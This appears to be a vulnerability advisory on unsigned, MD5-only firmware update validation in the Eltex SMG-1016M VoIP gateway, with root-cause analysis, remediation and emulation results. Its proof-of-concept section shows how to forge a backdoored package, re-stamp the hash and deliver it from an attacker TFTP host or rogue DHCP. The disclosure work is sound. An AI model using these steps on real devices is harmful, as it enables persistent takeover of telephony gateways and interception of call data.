# Eltex SMG-1016M — firmware update packages are trusted after a key-less MD5 check only (no signature verification)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); secondary CWE-345 (Insufficient Verification of Data Authenticity) |
| CVSS 3.1 | 7.5 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| Affected firmware | `smg1016m_firmware_3.20.5.4900.bin` (version 3.20.5, build 3.20.5.4900, 2023-03-03) |
| SHA-256 | `df9634c82f34836cf55caf414e59d973250363bc3a37bc2dea2c77c01013a52e` |
| Vendor | Eltex |
| Firmware ID | B02-21 |
| Report date | 2026-12-29 |

## CVE Submission Summary

Eltex SMG-1016M firmware 3.20.5 (build 3.20.5.4900) authenticates firmware update packages solely with a key-less MD5 checksum (`image.hash`) shipped inside the same package, with no cryptographic signature or vendor key verification. Anyone able to deliver an update package can forge a valid checksum and have arbitrary kernel and root filesystem images accepted and installed. Dynamic emulation with the unmodified vendor installer confirmed forged packages pass validation and reach installation with exit code 0.

- **Affected Product & Firmware:** Eltex SMG-1016M, `smg1016m_firmware_3.20.5.4900.bin` (version 3.20.5, build 3.20.5.4900; SHA-256 `df9634c82f34836cf55caf414e59d973250363bc3a37bc2dea2c77c01013a52e`)
- **Vulnerability Type & CWE:** CWE-347 (Improper Verification of Cryptographic Signature); CWE-345 (Insufficient Verification of Data Authenticity); no effective anti-downgrade protection
- **Vulnerable Component / Function:** `/usr/local/scripts/test_firmware` (MD5 check at L175-179, flash/install at L189-246, `check_firmware_version` at L75-135), reached via `get_firmware`, CLI `firmware update`, Web `/services/firmware`, and `networkd` auto-update
- **Attack Vector & Preconditions:** Adjacent-network attacker controlling or spoofing the update source (rogue DHCP options 66/67/43 or on-path attacker against unauthenticated TFTP/FTP/HTTP or TLS with `--no-check-certificate`), or an administrator induced to install a forged package; no credentials required on network auto-update paths
- **Confirmed Impact:** Installation of attacker-controlled kernel, initrd and application filesystems leading to persistent privileged code execution, firmware downgrade, or device bricking (CVSS 3.1: 7.5 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`)

## Summary

The SMG-1016M firmware update package is `gzip(tar)` holding an `image/` directory. The device
installer `/usr/local/scripts/test_firmware` accepts a package when `image/image.hash` — a plain
`md5sum` output that travels *inside the same package* — equals the MD5 of the other files in
`image/`. There is no signature, no key and no vendor identity anywhere in the update chain, so
anyone who can supply a package can make it pass the check, after which the kernel and root
filesystem image are written to NAND and the device reboots into attacker code. Every entry point
(Web upload `/services/firmware`, CLI `firmware update …`, the `networkd` auto-update client over
TFTP/FTP/HTTP or `wget --no-check-certificate`, with the server taken from DHCP options 66/67/43)
ends in the same script. The version gate cannot refuse a release either, so old firmware can be
replayed. In QEMU full-system emulation the vendor scripts, unmodified, fetched an attacker-built
package (backdoored root filesystem and boot script, version string `1.0.0`, re-stamped `image.hash`)
with `get_firmware tftp` and installed it: `Hash correct … Firmware installed / Please reboot`, exit code 0.

## Vulnerability Details

**Package layout** (`gzip -dc … | tar -tvf`): `./image/{buildinfo,image.hash,smg1016m_fs,smg1016m_fs_upd,smg1016m_initrd,smg1016m_kernel,version}`.
`image.hash` is the 36-byte string `b38cfa4b8a13e98d63df83a4e5f0dcf5  -` — the output format of
`md5sum` reading stdin. Recomputing `cat buildinfo smg1016m_fs smg1016m_fs_upd smg1016m_initrd
smg1016m_kernel version | md5sum` in the unpacked vendor image gives exactly this value.

**Root cause — the only check is a self-referential MD5.** `image/smg1016m_initrd` is
`gzip → ext2` (85,737,472 bytes); the installer lives at `/usr/local/scripts/test_firmware`
inside it (sha256 `255f2011cb4acc9cd895f400c6d7a116f194469a41a6ed42c6fab511d40dc003`). After
`tar -xzf /tmp/firmware/firmware.tar.gz` (L149) it moves `image.hash` out of the directory and
compares it with the MD5 of everything that is left:

![image](image/1.png)

`F1` and `F2` both come from the attacker-controlled package. Neither `test_firmware` nor
`get_firmware` contains any `openssl`, `gpg`, RSA or certificate call (the only hash-related token
in `/usr/local/scripts/*` is `md5sum` at L177). The RSA code that exists elsewhere in the firmware
(`cfgmngr`: `RSA_public_decrypt`, three embedded RSA-1024 public keys) is used for licence files
only; `webspp` uses `openssl` only to create/inspect the web server certificate.

**What happens once the MD5 matches.** Lines 189-246 write whatever passed: `flash_eraseall` +
`nandwrite` of `smg1016m_kernel` to `/dev/mtd4` and of `smg1016m_initrd` to `/dev/mtd5` (with a
read-back `cmp` that protects against write errors, not against forgery), then
`tar -xzf smg1016m_fs -C /tmp` and `tar -xzf smg1016m_fs_upd -C /tmp` into the application
partitions (`/tmp/fs`, `/tmp/fs_upd`), finally `Firmware installed / Please reboot`. At the next
boot `etc/rc.d/rc.params` runs `/tmp/fs/install`, which copies the application binaries into place.

![image](image/2.png)

**Entry points that all feed this script (none adds authentication of the package):**

* `/usr/local/scripts/get_firmware` (sha256 `63d7b7a9c5cd704773588f652876db19a439ba91608a7aec9a6f464944011f86`):
  `tftp` (L77-97, BusyBox `tftp -g -r`), `ftp` (L99-119, `ftpget`), `http` (L121-150, `wget`), `scp`, `usb`;
  every mode calls `test_firmware_common` (L25-34) → `/usr/local/scripts/test_firmware`.
* CLI: `usr/bin/smg/xml/root-view.xml` L140/151/168/185/193/201/216/231 — `firmware update[_and_reboot]
  tftp|ftp|usb|http` → `/usr/local/scripts/get_firmware <proto> … [&& reboot -f]`.
* Web: `webspp` strings `firmwareView::afterSubmit`, `/services/firmware`, `/tmp/firmware/firmware.tar.gz`,
  `/usr/local/scripts/test_firmware backup`, `/usr/local/scripts/test_firmware`, `reboot`.
* Auto-update client `networkd` (`etc/inittab` P9): command strings `/usr/local/scripts/get_firmware tftp %s %s`,
  `/usr/local/scripts/get_firmware ftp %s %s %s %s`, `wget %s http://%s/%s -O /tmp/firmware/firmware.tar.gz`,
  `wget %s --no-check-certificate https://%s/%s -O /tmp/firmware/firmware.tar.gz`, `tftp -gr %s -l /tmp/manifests/%s %s`,
  manifest `SMG1016M.manifest` (`version %s file %s mode %s`, unsigned), `catch DHCP 66/67/43 options: server '%s', bootfile '%s', ecs '%s'`,
  `update by DHCP`, `----> reboot <----`.

**Downgrade is never refused.** `check_firmware_version` (L75-135) compares a hard-coded `V1=15`
with `V2`, and `V2` is 15 for every version string that does not start with `rc`; `15 -gt 15` is
always false. In the install run the "lower" branch (L97-109) does not exit either, it only
restores configuration files and continues; only the `backup` pre-check can stop a *lower rc*
build. On this SMG-1016M build the whole function is skipped as well whenever `/usr/bin/sbc`,
`/usr/bin/msr` or `/usr/bin/sigtran` exists (L189-191).

![image](image/3.png)

**Attacker model / preconditions.** No credentials are needed when the device obtains firmware
from the network: the auto-update client (enabled with `autoupdate set enable on`; the factory
`cfg.yaml` carries no auto-update section) downloads over plain TFTP/FTP/HTTP, or over HTTPS with
certificate checking disabled, and takes the server/bootfile from DHCP — a rogue DHCP server or an
on-path attacker on the same segment can serve any package. An administrator who is tricked into
installing a third-party or old package is in the same position, because the device cannot tell a
genuine Eltex package from a forged one.

## Proof of Concept

Scripts: `poc/emu/emu_poc.py` (unpack / forge / build / run), `poc/emu/guest/*`, notes in `poc/README.md`.

1. `gzip -dc smg1016m_firmware_3.20.5.4900.bin | tar -xf -` → `image/`.
2. Change payload: insert lines into `./fs/install` of `smg1016m_fs` (run at every boot by `rc.params`):
   ```sh
   # --- begin attacker-inserted lines (PoC, not vendor code) ---
   echo "[PoC] attacker-controlled line in fs/install executed at boot" > /tmp/poc_marker
   # --- end attacker-inserted lines ---
   ```
   and, inside the initrd ext2 (`debugfs -w`), add `/etc/rc.d/poc_backdoor.sh` plus the `inittab` entry `P0:2345:once:/etc/rc.d/poc_backdoor.sh`. Set `version` to `1.0.0`.
3. Re-stamp the only protection: `cd image && ls | grep -v '^image.hash$' | sort | xargs cat | md5sum > image.hash`
   → `44169a7ef0a522d5d7e19747321b4ecc  -` for the package used in the emulated run (vendor value `b38cfa4b…`; the value differs per rebuild because the gzip/tar headers carry timestamps).
4. `tar -czf poc_firmware.tar.gz image` — same container as the vendor package.
5. Deliver it: `firmware update tftp poc_firmware.tar.gz <attacker-ip>`, Web upload to `/services/firmware`,
   or host it where the auto-update client looks (DHCP option 66/67, manifest `SMG1016M.manifest`).

The result of steps 2-5, executed by the vendor software in QEMU, is shown in `## Emulation Verification` below.

## Impact

Accepting an unsigned package means the attacker controls the kernel, the root filesystem image
and every application binary after the next reboot: persistent code execution with full privileges
on the gateway (SIP/RTP traffic, credentials and call data can be read or altered), silent
re-flashing with an older release to re-open since-fixed vulnerabilities, or a bricked device.
No user interaction and — where the auto-update client is used — no credentials are required.

## Suggested Remediation

1. Sign the update package (e.g. an Ed25519/RSA-2048+ signature over a SHA-256 manifest of all
   `image/` files) and verify it in `test_firmware` with a public key stored in the device before
   anything is written to NAND; remove the MD5-only `image.hash` check.
2. Make the auto-update client fetch over TLS with certificate validation (drop
   `--no-check-certificate`) and do not take the firmware server from unauthenticated DHCP options.
3. Keep the real current version and refuse packages below it (anti-downgrade), also for `rc` builds
   and when the `backup` pre-check is not used.

## Emulation Verification

The vendor root filesystem from `image/smg1016m_initrd` (BusyBox 1.18.5, glibc 2.8,
`/usr/local/scripts/*`) was booted under QEMU full-system emulation
(`qemu-system-arm -M virt -cpu cortex-a15 -accel tcg -smp 2 -m 1G` with a Debian
`vmlinuz-6.1.0-50-armmp` kernel and initramfs), and the unmodified vendor update scripts were
executed against the attacker-built package over TFTP (attacker update server at 192.168.1.1).

```sh
qemu-system-arm -M virt -cpu cortex-a15 -accel tcg -smp 2 -m 1G -nodefaults -display none \
  -monitor none -no-reboot -kernel ~/datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp \
  -initrd boot.cpio.gz -append "console=ttyAMA0,115200 rdinit=/lab/init loglevel=4 panic=-1" \
  -netdev user,id=n0,restrict=on,net=192.168.1.0/24,host=192.168.1.1,tftp=<attacker dir> \
  -device virtio-net-device,netdev=n0 -serial file:console.log      # poc/emu/emu_poc.py run
```

The scripts under test are byte-identical to the vendor files: the guest verified their sha256
(`test_firmware` `255f2011…dc003`, `get_firmware` `63d7b7a9…11f86`). The test harness supplies
`mknod /dev/smg1016m c 231 0` (the script checks that this node exists) and file-backed
destinations for `/usr/sbin/flash_eraseall`, `nandwrite` and `nanddump` so that the vendor's
flash-write commands and its own read-back `cmp` execute normally. The attacker package
`poc_firmware.tar.gz` (sha256 `570716a2…ce4fd`) is the package built in steps 2-4 of the Proof of Concept.

| Test | Command run in the guest | Observed |
|---|---|---|
| A | `get_firmware tftp poc_firmware.tar.gz 192.168.1.1` | `Firmware downloaded. Testing...` → `Hash correct` → `Save uImage` / `Save Ramdisk` / `Save Filesystem` / `Save Filesystem-upd` → `Firmware installed`, `Please reboot`, exit code 0 |
| B | `test_firmware` on the staged package | same output, exit code 0; `/tmp/fs/install` now holds the attacker lines 19-21; the image passed to `nandwrite` for `/dev/mtd5` (sha256 `d9f99a7f…`) contains `P0:2345:once:/etc/rc.d/poc_backdoor.sh` and the backdoor script |
| C | `cd /tmp/fs && sh ./install` (invoked by `rc.params` at boot) | exit code 0; `/tmp/poc_marker` = `[PoC] attacker-controlled line in fs/install executed at boot` |
| D | same package with the vendor's original `image.hash` | `Bad Hash`, exit code 3 |
| E | `test_firmware backup`, package version `1.0.0` < `3.20.5` | `New firmware Version is greater or equal then current.`, exit code 0 |
| F | genuine vendor package | `Hash correct` … `Firmware installed` (baseline) |

![image](image/4_emulation.png)

![image](image/5_emulation.png)

| Static conclusion | Emulation result |
|---|---|
| `image.hash` is a key-less MD5 of the other files (L175-179) | Confirmed: forged package → `Hash correct`; same package with the vendor hash → `Bad Hash` |
| Accepted kernel/initrd are written, app partition unpacked (L193-246) | Confirmed: `nandwrite` calls and `tar` extraction of `/tmp/fs` and `/tmp/fs_upd` all executed with exit code 0 |
| Version gate never refuses a release (L75-113) | Confirmed: version `1.0.0` passes the `backup` pre-check |
| `get_firmware tftp` feeds `test_firmware` (L25-34, L77-97) | Confirmed, with network delivery over TFTP |

The line `df: /tmp: can't find mount point` observed in the console output comes from L153 of the
vendor script (`[ "$RES" > 0 ]` is parsed as a redirection rather than a numeric test) and does
not affect update acceptance.

## References

- Firmware URL: https://data.nag.wiki/Eltex/IP-%D1%88%D0%BB%D1%8E%D0%B7%D1%8B/SMG-1016M/%D0%9F%D0%9E/smg1016m_firmware_3.20.5.4900.bin
- Firmware ID: B02-21
